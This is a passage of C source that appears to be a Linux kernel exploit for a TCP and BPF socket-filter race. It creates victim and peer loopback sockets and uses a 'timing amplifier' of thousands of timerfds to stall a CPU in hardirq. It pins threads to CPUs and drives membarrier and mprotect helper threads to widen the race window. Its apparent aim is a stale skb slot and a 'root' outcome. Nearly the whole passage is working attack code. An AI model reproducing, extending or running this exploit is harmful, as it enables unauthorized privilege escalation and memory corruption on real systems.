						  UINT32_MAX);
	if (index != BPF_MAXINSNS)
		goto malformed;
	return program;

malformed:
	free(program);
	errno = EINVAL;
	return NULL;
}

static int distinct_make_victim(const struct sock_filter *filter,
				uint16_t port,
				struct sockaddr_in6 *bound_address)
{
	struct sockaddr_in6 address;
	socklen_t length = sizeof(*bound_address);
	int fd;
	int saved;
	int one = 1;
	int zero = 0;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		saved = errno;
		goto failure;
	}
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_port = htons(port);
	address.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&address, sizeof(address)) != 0 ||
	    listen(fd, 16) != 0) {
		saved = errno;
		goto failure;
	}
	saved = attach_hot_filter(fd, filter);
	if (saved != 0)
		goto failure;
	if (getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		saved = errno;
		goto failure;
	}
	bound_address->sin6_addr = in6addr_loopback;
	return fd;

failure:
	close(fd);
	return -saved;
}

static int distinct_make_q(uint16_t port,
			   struct sockaddr_in6 *bound_address)
{
	socklen_t length = sizeof(*bound_address);
	int fd;
	int one = 1;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	memset(bound_address, 0, sizeof(*bound_address));
	bound_address->sin6_family = AF_INET6;
	bound_address->sin6_port = htons(port);
	bound_address->sin6_addr = in6addr_loopback;
	if (bind(fd, (struct sockaddr *)bound_address,
		 sizeof(*bound_address)) != 0 ||
	    getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	return fd;
}

static void distinct_old_init(struct distinct_old_arg *argument,
			      uint16_t port, int cpu)
{
	memset(argument, 0, sizeof(*argument));
	atomic_init(&argument->ready, 0);
	atomic_init(&argument->go, 0);
	atomic_init(&argument->cancel, 0);
	atomic_init(&argument->armed, 0);
	atomic_init(&argument->done, 0);
	atomic_init(&argument->error, 0);
	atomic_init(&argument->storm_armed, 0);
	argument->storm_expire_ns = 0;
	atomic_init(&argument->mb_start, 0);
	atomic_init(&argument->mb_count, 0);
	atomic_init(&argument->mp_count, 0);
	atomic_init(&argument->mb_helper_ready, 0);
	atomic_init(&argument->mb_helper_error, 0);
	atomic_init(&argument->mb_stop, 0);
	argument->port = port;
	argument->cpu = cpu;
	argument->fd = -1;
}

/* Application-domain timing amplifier: arm a large pool of timerfds on the
 * old CPU so their simultaneous hrtimer expiry stalls that CPU in hardirq
 * long enough for the V/Q connection to handshake while the classic BPF
 * socket filter is paused mid-execution. */
static int *g_storm_fds;
static unsigned int g_storm_count;
static bool g_storm_enabled;
static uint64_t g_storm_lead_ns = UINT64_C(15000000);
static uint64_t g_storm_send_before_ns = UINT64_C(80000);
static uint64_t g_storm_setup_ns;
static uint64_t g_storm_attempt_send_before_ns;

static void distinct_storm_prepare(void)
{
	unsigned long wanted = 6000UL;
	const char *e;
	unsigned int made = 0;

	if (g_storm_fds != NULL)
		return;
	e = getenv("STORM_TIMERS");
	if (e != NULL)
		wanted = strtoul(e, NULL, 0);
	if (wanted == 0UL) {
		g_storm_enabled = false;
		fprintf(stderr, "STORM_PREPARE disabled\n");
		return;
	}
	e = getenv("STORM_LEAD_US");
	if (e != NULL && strtoul(e, NULL, 0) != 0UL)
		g_storm_lead_ns = strtoull(e, NULL, 0) * UINT64_C(1000);
	e = getenv("STORM_SEND_BEFORE_US");
	if (e != NULL)
		g_storm_send_before_ns = strtoull(e, NULL, 0) * UINT64_C(1000);
	if (wanted > 60000UL)
		wanted = 60000UL;
	g_storm_fds = calloc(wanted, sizeof(int));
	if (g_storm_fds == NULL) {
		g_storm_enabled = false;
		fprintf(stderr, "STORM_PREPARE calloc_failed\n");
		return;
	}
	for (; made < wanted; made++) {
		int fd = timerfd_create(CLOCK_MONOTONIC, 0);

		if (fd < 0)
			break;
		g_storm_fds[made] = fd;
	}
	g_storm_count = made;
	g_storm_enabled = made >= 100U;
	fprintf(stderr, "STORM_PREPARE requested=%lu made=%u lead_us=%llu send_before_us=%llu enabled=%d\n",
		wanted, made,
		(unsigned long long)(g_storm_lead_ns / 1000ULL),
		(unsigned long long)(g_storm_send_before_ns / 1000ULL),
		g_storm_enabled ? 1 : 0);
}

static void distinct_storm_cleanup(void)
{
	unsigned int i;

	if (g_storm_fds == NULL)
		return;
	for (i = 0; i < g_storm_count; i++)
		if (g_storm_fds[i] >= 0)
			(void)close(g_storm_fds[i]);
	free(g_storm_fds);
	g_storm_fds = NULL;
	g_storm_count = 0;
	g_storm_enabled = false;
}

static void *distinct_old_thread(void *opaque)
{
	struct distinct_old_arg *argument = opaque;
	struct sockaddr_in6 address;
	int error_number;

	(void)pthread_setname_np(pthread_self(), "distinct-old");
	error_number = pin_current_thread(argument->cpu);
	if (error_number != 0)
		goto failure;
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_addr = in6addr_loopback;
	address.sin6_port = htons(argument->port);
	argument->fd = socket(AF_INET6,
			      SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (argument->fd < 0) {
		error_number = errno;
		goto failure;
	}
	error_number = set_integer_option(argument->fd, IPPROTO_TCP,
					  TCP_NODELAY, 1);
	if (error_number != 0)
		goto failure;
	if (lab_old_payload != NULL) {
		int old_sndbuf = 8 * 1024 * 1024;
		(void)setsockopt(argument->fd, SOL_SOCKET, SO_SNDBUF,
				 &old_sndbuf, sizeof(old_sndbuf));
	}
	error_number = connect_until(argument->fd, (struct sockaddr *)&address,
				     sizeof(address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (error_number != 0)
		goto failure;
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	while (atomic_load_explicit(&argument->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&argument->cancel,
					 memory_order_relaxed) != 0 || stopping()) {
			error_number = ECANCELED;
			goto failure;
		}
		(void)distinct_futex_wait(&argument->go, 0);
	}
	if (atomic_load_explicit(&argument->cancel,
				 memory_order_acquire) != 0) {
		error_number = ECANCELED;
		goto failure;
	}
	if (g_storm_enabled) {
		struct itimerspec its;
		uint64_t expire = 0;
		uint64_t sb_attempt = __atomic_load_n(
			&g_storm_attempt_send_before_ns, __ATOMIC_ACQUIRE);
		uint64_t send_before = sb_attempt != 0 ?
			sb_attempt : g_storm_send_before_ns;
		uint64_t late_tol = send_before > UINT64_C(30000) ?
			(send_before - UINT64_C(30000) > UINT64_C(20000) ?
			 UINT64_C(20000) : send_before - UINT64_C(30000)) : 0;
		unsigned int storm_index;
		int timing_try;

		for (timing_try = 0; timing_try < 2; timing_try++) {
			uint64_t target;
			int arm_try;

			for (arm_try = 0; arm_try < 4; arm_try++) {
				uint64_t est = g_storm_setup_ns;
				uint64_t margin = send_before +
					UINT64_C(15000000);
				uint64_t need = est != 0 ?
					est + margin :
					UINT64_C(40000000);
				uint64_t lead = g_storm_lead_ns;
				uint64_t arm_start, setup;

				if (lead < need)
					lead = need;
				expire = monotonic_ns() + lead;
				memset(&its, 0, sizeof(its));
				its.it_value.tv_sec =
					(time_t)(expire /
						 UINT64_C(1000000000));
				its.it_value.tv_nsec =
					(long)(expire %
					       UINT64_C(1000000000));
				arm_start = monotonic_ns();
				for (storm_index = 0;
				     storm_index < g_storm_count;
				     storm_index++)
					(void)timerfd_settime(
						g_storm_fds[storm_index],
						TFD_TIMER_ABSTIME, &its, NULL);
				setup = monotonic_ns() - arm_start;
				g_storm_setup_ns = setup;
				if (monotonic_ns() + send_before +
					    UINT64_C(1000000) < expire)
					break;
			}
			__atomic_store_n(&argument->storm_expire_ns, expire,
					 __ATOMIC_RELEASE);
			target = expire > send_before ?
				expire - send_before : 0;
			{
				uint64_t now = monotonic_ns();

				if (target > now + UINT64_C(10000000)) {
					uint64_t wake =
						target - UINT64_C(10000000);
					struct timespec ts;

					ts.tv_sec = (time_t)(wake /
						UINT64_C(1000000000));
					ts.tv_nsec = (long)(wake %
						UINT64_C(1000000000));
					while (clock_nanosleep(
							CLOCK_MONOTONIC,
							TIMER_ABSTIME, &ts,
							NULL) != 0 &&
					       errno == EINTR) {
						if (atomic_load_explicit(
							    &argument->cancel,
							    memory_order_acquire) != 0 ||
						    stopping()) {
							error_number =
								ECANCELED;
							goto failure;
						}
					}
				}
			}
			while (monotonic_ns() < target) {
				if (atomic_load_explicit(
					    &argument->cancel,
					    memory_order_acquire) != 0 ||
				    stopping()) {
					error_number = ECANCELED;
					goto failure;
				}
				cpu_relax_local();
			}
			{
				uint64_t started = monotonic_ns();

				if (started <= target + late_tol &&
				    started + UINT64_C(20000) <= expire)
					break;
			}
		}
		atomic_store_explicit(&argument->storm_armed, 1,
				      memory_order_release);
	}
	atomic_store_explicit(&argument->armed, 1, memory_order_release);
	if (lab_old_delay_us != 0U)
		busy_wait_us(lab_old_delay_us);
	argument->send_start_ns = monotonic_ns();
	error_number = send_once(argument->fd,
				 lab_old_payload != NULL ?
					 (const void *)lab_old_payload :
					 (const void *)"P",
				 lab_old_payload != NULL ?
					 lab_old_payload_len : 1U);
	argument->send_end_ns = monotonic_ns();
	if (error_number != 0)
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;

failure:
	atomic_store_explicit(&argument->error,
			      error_number != 0 ? error_number : EIO,
			      memory_order_release);
	atomic_store_explicit(&argument->storm_armed, 1, memory_order_release);
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	atomic_store_explicit(&argument->armed, 1, memory_order_release);
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;
}

#ifdef PHONE_CHILD_OLD
#ifndef MEMBARRIER_CMD_PRIVATE_EXPEDITED
#define MEMBARRIER_CMD_PRIVATE_EXPEDITED (1 << 3)
#define MEMBARRIER_CMD_REGISTER_PRIVATE_EXPEDITED (1 << 4)
#endif

#ifdef PHONE_MEMBARRIER
struct distinct_mb_arg {
	struct distinct_old_arg *argument;
	int cpu;
};

static void *distinct_old_mb_worker(void *opaque)
{
	struct distinct_mb_arg *mb = opaque;
	struct distinct_old_arg *argument = mb->argument;
	cpu_set_t set;

	atomic_fetch_add_explicit(&argument->mb_helper_ready, 1,
				  memory_order_release);
	CPU_ZERO(&set);
	CPU_SET(mb->cpu, &set);
	(void)sched_setaffinity(0, sizeof(set), &set);
	while (!atomic_load_explicit(&argument->mb_start,
				     memory_order_acquire) &&
	       !atomic_load_explicit(&argument->mb_stop,
				     memory_order_acquire))
		cpu_relax_local();
	if (atomic_load_explicit(&argument->mb_stop, memory_order_acquire))
		return NULL;
	while (!atomic_load_explicit(&argument->mb_stop,
				     memory_order_acquire))
		if (syscall(SYS_membarrier,
			    MEMBARRIER_CMD_PRIVATE_EXPEDITED, 0, 0) == 0)
			atomic_fetch_add_explicit(&argument->mb_count, 1,
						  memory_order_relaxed);
	return NULL;
}
#endif

#ifdef PHONE_MPROTECT
struct distinct_mp_arg {
	struct distinct_old_arg *argument;
	int cpu;
	void *page;
	size_t length;
};

static void *distinct_old_mp_worker(void *opaque)
{
	struct distinct_mp_arg *mp = opaque;
	struct distinct_old_arg *argument = mp->argument;
	cpu_set_t set;
	int prot = PROT_READ;

	CPU_ZERO(&set);
	CPU_SET(mp->cpu, &set);
	(void)sched_setaffinity(0, sizeof(set), &set);
	for (size_t offset = 0; offset < mp->length; offset += 4096U)
		((volatile unsigned char *)mp->page)[offset] = 1U;
	atomic_fetch_add_explicit(&argument->mb_helper_ready, 1,
				  memory_order_release);
	while (!atomic_load_explicit(&argument->mb_start,
				     memory_order_acquire) &&
	       !atomic_load_explicit(&argument->mb_stop,
				     memory_order_acquire))
		cpu_relax_local();
	if (atomic_load_explicit(&argument->mb_stop, memory_order_acquire))
		return NULL;
	while (!atomic_load_explicit(&argument->mb_stop,
				     memory_order_acquire)) {
		if (mprotect(mp->page, mp->length, prot) == 0)
			atomic_fetch_add_explicit(&argument->mp_count, 1,
						  memory_order_relaxed);
		prot = prot == PROT_READ ? PROT_NONE : PROT_READ;
	}
	return NULL;
}
#endif

static void distinct_child_close_inherited_fds(void)
{
#ifdef __NR_close_range
	if (syscall(__NR_close_range, 3U, ~0U, 0) == 0)
		return;
#endif
	{
		struct rlimit limit;
		unsigned int max_fd = 4096U;
		unsigned int fd;

		if (getrlimit(RLIMIT_NOFILE, &limit) == 0 &&
		    limit.rlim_cur < (rlim_t)max_fd)
			max_fd = (unsigned int)limit.rlim_cur;
		for (fd = 3U; fd < max_fd; fd++)
			(void)close((int)fd);
	}
}

static pid_t distinct_spawn_old_process(struct distinct_old_arg *argument)
{
	pid_t pid = fork();

	if (pid == 0) {
		int helpers_created = 0;
		uint64_t wait_deadline;

		distinct_child_close_inherited_fds();
		wait_deadline = monotonic_ns() + UINT64_C(200000000);
#ifdef PHONE_MEMBARRIER
		pthread_t helpers[2];
		struct distinct_mb_arg mb_args[2];
		int helper_error;

		if (syscall(SYS_membarrier,
			    MEMBARRIER_CMD_REGISTER_PRIVATE_EXPEDITED,
			    0, 0) == 0) {
			for (int i = 0; i < 2; i++) {
				mb_args[i].argument = argument;
				mb_args[i].cpu = i;
				helper_error = pthread_create(
					&helpers[i], NULL,
					distinct_old_mb_worker, &mb_args[i]);
				if (helper_error == 0) {
					helpers_created++;
				} else {
					atomic_store_explicit(
						&argument->mb_helper_error,
						helper_error,
						memory_order_release);
				}
			}
		} else {
			atomic_store_explicit(&argument->mb_helper_error,
					      -EPERM, memory_order_release);
		}
#endif
#ifdef PHONE_MPROTECT
		pthread_t mp_helpers[2];
		struct distinct_mp_arg mp_args[2];
		for (int i = 0; i < 2; i++) {
			int helper_error;
			void *page;

			page = mmap(NULL, 2U * 1024U * 1024U,
				    PROT_READ | PROT_WRITE,
				    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
			if (page == MAP_FAILED)
				continue;
			mp_args[i].argument = argument;
			mp_args[i].cpu = i;
			mp_args[i].page = page;
			mp_args[i].length = 2U * 1024U * 1024U;
			helper_error = pthread_create(
				&mp_helpers[i], NULL,
				distinct_old_mp_worker, &mp_args[i]);
			if (helper_error == 0) {
				helpers_created++;
			} else {
				atomic_store_explicit(
					&argument->mb_helper_error,
					helper_error,
					memory_order_release);
			}
		}
#endif
		while (helpers_created > 0 &&
		       atomic_load_explicit(&argument->mb_helper_ready,
					    memory_order_acquire) <
			       helpers_created &&
		       monotonic_ns() < wait_deadline)
			cpu_relax_local();
		(void)distinct_old_thread(argument);
#ifdef PHONE_OLD_HOLD
		atomic_store_explicit(&argument->mb_stop, 1,
				      memory_order_release);
		for (;;)
			pause();
#else
		argument->fd = -1;
		_exit(0);
#endif
	}
	return pid;
}
#endif

static void distinct_lane_init(struct distinct_dual_lane *lane, int fd,
			       int cpu, bool sender,
			       const struct sockaddr_in6 *destination,
			       struct distinct_old_arg *old)
{
	memset(lane, 0, sizeof(*lane));
	atomic_init(&lane->ready, 0);
	atomic_init(&lane->go, 0);
	atomic_init(&lane->cancel, 0);
	atomic_init(&lane->done, 0);
	lane->fd = fd;
	lane->cpu = cpu;
	lane->actual_cpu = -1;
	lane->sender = sender;
	lane->destination = *destination;
	lane->old = old;
	lane->early_l = -1;
	lane->early_v = -1;
	lane->late_l = -1;
	lane->late_v = -1;
	lane->accepted_fd = -1;
	lane->listener_mode = false;
}

static void distinct_sample_v(struct distinct_dual_lane *lane, ssize_t sent,
			      bool early)
{
	if (early)
		lane->early_v = sent;
	else
		lane->late_v = sent;
	if (sent != (ssize_t)OOO_LEN)
		return;
	lane->v_send_ns = monotonic_ns();
	lane->v_done = true;
	lane->l_before_v = lane->l_done;
	lane->peer_inflight_at_v =
		atomic_load_explicit(&lane->old->done,
				     memory_order_acquire) == 0;
	lane->peer_inflight_sampled = true;
}

static int distinct_lane_connect_until(int fd,
				       const struct sockaddr *address,
				       socklen_t address_length,
				       uint64_t deadline_ns)
{
	unsigned int fast_attempts = 0;

	for (;;) {
		int result = connect(fd, address, address_length);

		if (result == 0 || (result < 0 && errno == EISCONN))
			return 0;
		if (result < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		if (fast_attempts >= DISTINCT_FAST_CONNECTS)
			break;
		fast_attempts++;
		cpu_relax_local();
	}

	for (;;) {
		struct pollfd descriptor = { .fd = fd, .events = POLLOUT };
		uint64_t now = monotonic_ns();
		uint64_t remaining_ns;
		int timeout_ms;
		int result;
		int socket_error = 0;
		socklen_t error_length = sizeof(socket_error);

		if (interrupted != 0 || now >= deadline_ns)
			return ETIMEDOUT;
		remaining_ns = deadline_ns - now;
		timeout_ms = (int)((remaining_ns + UINT64_C(999999)) /
				   UINT64_C(1000000));
		if (timeout_ms < 1)
			timeout_ms = 1;
		result = poll(&descriptor, 1, timeout_ms);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (result == 0)
			return ETIMEDOUT;
		if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &socket_error,
			       &error_length) != 0)
			return errno;
		return socket_error;
	}
}

static void *distinct_dual_thread(void *opaque)
{
	struct distinct_dual_lane *lane = opaque;
	unsigned char lost[LOST_LEN];
	unsigned char victim_data[OOO_LEN];
	int result;
	int saved;

	(void)pthread_setname_np(pthread_self(),
				lane->sender ? "distinct-q" : "distinct-v");
	lane->final_error = pin_current_thread(lane->cpu);
	if (lane->final_error != 0)
		goto out;
	if (lane->sender && distinct_dual_prefill_hook)
		distinct_dual_prefill_hook(lane->cpu);
	memset(lost, 'L', sizeof(lost));
	memset(victim_data, 'V', sizeof(victim_data));
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	while (atomic_load_explicit(&lane->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_relaxed) != 0 || stopping()) {
			lane->final_error = ECANCELED;
			goto out;
		}
		cpu_relax_local();
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
		lane->final_error = ECANCELED;
		goto out;
	}
	while (!stopping() && monotonic_ns() < lane->start_ns)
		cpu_relax_local();
	lane->connect_start_ns = monotonic_ns();
	result = connect(lane->fd,
			 (const struct sockaddr *)&lane->destination,
			 sizeof(lane->destination));
	saved = result == 0 ? 0 : errno;
	lane->connect_return_ns = monotonic_ns();
	lane->first_connect_errno = saved;
	if (result != 0 && saved != EINPROGRESS && saved != EALREADY &&
	    saved != EINTR && saved != EISCONN) {
		lane->final_error = saved;
		goto out;
	}
	if (lane->sender) {
		lane->early_l = send(lane->fd, lost, sizeof(lost),
				     MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->early_l == (ssize_t)sizeof(lost);
		distinct_sample_v(lane,
			send(lane->fd, victim_data, sizeof(victim_data),
			     MSG_DONTWAIT | MSG_NOSIGNAL), true);
		/* The fclone skbs that later become the stale slot are
		 * allocated by these sends.  Record the CPU before the
		 * connect poll/join can migrate the thread. */
		lane->actual_cpu = sched_getcpu();
	}
	lane->final_error = distinct_lane_connect_until(
		lane->fd, (const struct sockaddr *)&lane->destination,
		sizeof(lane->destination), lane->deadline_ns);
	if (lane->final_error != 0)
		goto out;
	lane->connected_ns = monotonic_ns();
	if (lane->sender && !lane->l_done) {
		lane->late_l = send(lane->fd, lost, sizeof(lost),
				    MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->late_l == (ssize_t)sizeof(lost);
	}
	if (lane->sender && lane->l_done && !lane->v_done)
		distinct_sample_v(lane,
			send(lane->fd, victim_data, sizeof(victim_data),
			     MSG_DONTWAIT | MSG_NOSIGNAL), false);
	if (lane->sender && (!lane->l_done || !lane->v_done))
		lane->final_error = errno != 0 ? errno : EIO;

out:
	if (lane->actual_cpu < 0)
		lane->actual_cpu = sched_getcpu();
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	atomic_store_explicit(&lane->done, 1, memory_order_release);
	return NULL;
}

static void *distinct_q_listener_thread(void *opaque)
{
	struct distinct_dual_lane *lane = opaque;
	unsigned char lost[LOST_LEN];
	unsigned char victim_data[OOO_LEN];
	int accepted = -1;
	int saved = 0;

	(void)pthread_setname_np(pthread_self(), "distinct-qlist");
	lane->final_error = pin_current_thread(lane->cpu);
	if (lane->final_error != 0)
		goto out;
	if (distinct_dual_prefill_hook)
		distinct_dual_prefill_hook(lane->cpu);
	memset(lost, 'L', sizeof(lost));
	memset(victim_data, 'V', sizeof(victim_data));
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	while (atomic_load_explicit(&lane->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&lane->cancel, memory_order_relaxed) != 0 ||
		    stopping()) {
			lane->final_error = ECANCELED;
			goto out;
		}
		cpu_relax_local();
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
		lane->final_error = ECANCELED;
		goto out;
	}
	lane->connect_start_ns = monotonic_ns();
	for (;;) {
		accepted = accept(lane->fd, NULL, NULL);
		if (accepted >= 0)
			break;
		saved = errno;
		if (saved != EAGAIN && saved != EWOULDBLOCK && saved != EINTR) {
			lane->final_error = saved;
			goto out;
		}
		if (stopping() ||
		    atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
			lane->final_error = ECANCELED;
			goto out;
		}
		if (monotonic_ns() >= lane->deadline_ns) {
			lane->final_error = ETIMEDOUT;
			goto out;
		}
		{
			struct pollfd pfd = { .fd = lane->fd, .events = POLLIN };
			int pr = poll(&pfd, 1, 1);
			if (pr < 0 && errno != EINTR) {
				lane->final_error = errno;
				goto out;
			}
		}
	}
	lane->connect_return_ns = monotonic_ns();
	lane->connected_ns = lane->connect_return_ns;
	lane->accepted_fd = accepted;
	{
		int one = 1;
		(void)setsockopt(accepted, IPPROTO_TCP, TCP_NODELAY, &one,
				 sizeof(one));
	}
	lane->early_l = send(accepted, lost, sizeof(lost),
			     MSG_DONTWAIT | MSG_NOSIGNAL);
	lane->l_done = lane->early_l == (ssize_t)sizeof(lost);
	distinct_sample_v(lane,
		send(accepted, victim_data, sizeof(victim_data),
		     MSG_DONTWAIT | MSG_NOSIGNAL), true);
	if (!lane->l_done || !lane->v_done)
		lane->final_error = errno != 0 ? errno : EIO;
out:
	lane->actual_cpu = sched_getcpu();
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	atomic_store_explicit(&lane->done, 1, memory_order_release);
	return NULL;
}

static bool distinct_wait_lanes(struct distinct_dual_lane *v_lane,
				struct distinct_dual_lane *q_lane,
				atomic_int *field_v, atomic_int *field_q,
				uint64_t deadline_ns)
{
	while (atomic_load_explicit(field_v, memory_order_acquire) == 0 ||
	       atomic_load_explicit(field_q, memory_order_acquire) == 0) {
		(void)v_lane;
		(void)q_lane;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return false;
		cpu_relax_local();
	}
	return true;
}

static int distinct_run_dual_race(const struct distinct_config *config,
				  const struct sock_filter *filter,
				  int old_cpu, int morph_cpu, int v_cpu,
				  int q_cpu,
				  struct distinct_race_result *result)
{
	unsigned int attempt;

	memset(result, 0, sizeof(*result));
	result->victim_fd = -1;
	result->q_fd = -1;
	result->old_fd = -1;
	fprintf(stderr, "RACESTART attempts=%u delay_us=%u port_offset=%u cpus=%d/%d/%d/%d\n",
		config->attempts, config->delay_us, config->port_offset,
		old_cpu, morph_cpu, v_cpu, q_cpu);
	for (attempt = 1; attempt <= config->attempts && !stopping(); attempt++) {
		struct sockaddr_in6 victim_address;
		struct sockaddr_in6 q_address;
		struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
#ifdef PHONE_CHILD_OLD
		struct distinct_old_arg *old_shared = NULL;
#define old (*old_shared)
#else
		struct distinct_old_arg old;
#endif
		struct distinct_dual_lane v_lane;
		struct distinct_dual_lane q_lane;
#ifdef PHONE_CHILD_OLD
		pid_t old_pid = -1;
#else
		pthread_t old_thread_id;
#endif
		pthread_t v_thread_id;
		pthread_t q_thread_id;
		uint64_t start_ns;
#ifdef PHONE_WARM
		(void)pin_current_thread(v_cpu);
		busy_wait_us(50000);
		(void)pin_current_thread(q_cpu);
		busy_wait_us(50000);
#endif
		uint64_t deadline_ns;
		uint64_t morph_ns = 0;
		unsigned int victim_ooo = 0;
		unsigned int victim_ooo_after = 0;
		unsigned int victim_rmem = UINT_MAX;
		unsigned int victim_backlog = UINT_MAX;
		int victim_fd = -1;
		int q_fd = -1;
		int info_error = 0;
		int post_info_error = 0;
		int rmem_error = 0;
		int thread_error;
		bool old_started = false;
		bool v_started = false;
		bool q_started = false;
		bool old_joined = false;
		bool v_joined = false;
		bool q_joined = false;
		bool lanes_ready = false;
		bool lanes_done = false;
		bool morphed = false;
		bool candidate_gate;
		bool root_gate;
		bool usable_gate;
		bool connected;
		uint16_t victim_port = (uint16_t)(DISTINCT_BASE_PORT + lab_port_shift +
						   config->port_offset + attempt - 1U);
		uint16_t q_port = (uint16_t)(DISTINCT_BASE_PORT + lab_port_shift +
						DISTINCT_PORT_GAP + config->port_offset +
						attempt - 1U);

		fprintf(stderr, "RACEROUND a=%u\n", attempt);
		if (pin_current_thread(morph_cpu) != 0)
			return EINVAL;
		/* Rearm the flush guards before the victim/Q/V/old sockets and
		 * barrier setup, so the q_cpu cache/scheduler state left by the
		 * 1..16k guard sends has time to settle before the microsecond
		 * race window.  Doing this immediately before old.go collapsed the
		 * Stage B/C root hit rate once the guard pool was large. */
		if (distinct_dual_flush_hook) {
			distinct_dual_flush_hook();
			{
				const char *he = getenv("HOOK_WARM_US");

				if (he && *he) {
					unsigned long w = strtoul(he, NULL, 0);

					if (w != 0UL)
						busy_wait_us((unsigned int)w);
				}
			}
		}
#ifdef PHONE_CHILD_OLD
		old_shared = mmap(NULL, sizeof(*old_shared),
				  PROT_READ | PROT_WRITE,
				  MAP_SHARED | MAP_ANONYMOUS, -1, 0);
		if (old_shared == MAP_FAILED) {
			old_shared = NULL;
			info_error = ENOMEM;
			goto safe_round_done;
		}
		memset(old_shared, 0, sizeof(*old_shared));
		old_shared->fd = -1;
#endif
		victim_fd = distinct_make_victim(filter, victim_port,
						 &victim_address);
		if (victim_fd < 0) {
			info_error = -victim_fd;
			victim_fd = -1;
			goto safe_round_done;
		}
		q_fd = distinct_make_q(q_port, &q_address);
		if (q_fd < 0) {
			info_error = -q_fd;
			q_fd = -1;
			goto safe_round_done;
		}
		distinct_old_init(&old, ntohs(victim_address.sin6_port), old_cpu);
		distinct_lane_init(&v_lane, victim_fd, v_cpu, false, &q_address,
				   &old);
		distinct_lane_init(&q_lane, q_fd, q_cpu, true, &victim_address,
				   &old);
		{
			const char *qse = getenv("Q_LISTEN");
			q_lane.listener_mode = (qse && atoi(qse) != 0);
		}
		if (q_lane.listener_mode && listen(q_fd, 16) != 0) {
			info_error = errno;
			goto safe_round_done;
		}
#ifdef PHONE_CHILD_OLD
		old_pid = distinct_spawn_old_process(old_shared);
		if (old_pid < 0) {
			info_error = errno;
			goto safe_round_done;
		}
		old_started = true;
#endif
		thread_error = pthread_create(&v_thread_id, NULL,
					      distinct_dual_thread, &v_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		v_started = true;
		thread_error = pthread_create(&q_thread_id, NULL,
					      q_lane.listener_mode ?
					      distinct_q_listener_thread :
					      distinct_dual_thread, &q_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		q_started = true;
		lanes_ready = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.ready, &q_lane.ready,
			deadline_after_ms(BARRIER_TIMEOUT_MS));
		if (!lanes_ready) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
#ifndef PHONE_CHILD_OLD
		thread_error = pthread_create(&old_thread_id, NULL,
					      distinct_old_thread, &old);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		old_started = true;
#endif
		if (!distinct_wait_nonzero(&old.ready,
					   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
		    atomic_load_explicit(&old.error, memory_order_acquire) != 0) {
			info_error = atomic_load_explicit(&old.error,
						  memory_order_acquire);
			if (info_error == 0)
				info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		{
			const char *ce = getenv("COOL_MS");
			unsigned long cool_ms = ce ? strtoul(ce, NULL, 0) : 100UL;
			if (cool_ms > 0) {
				struct timespec cts;
				cts.tv_sec = (time_t)(cool_ms / 1000UL);
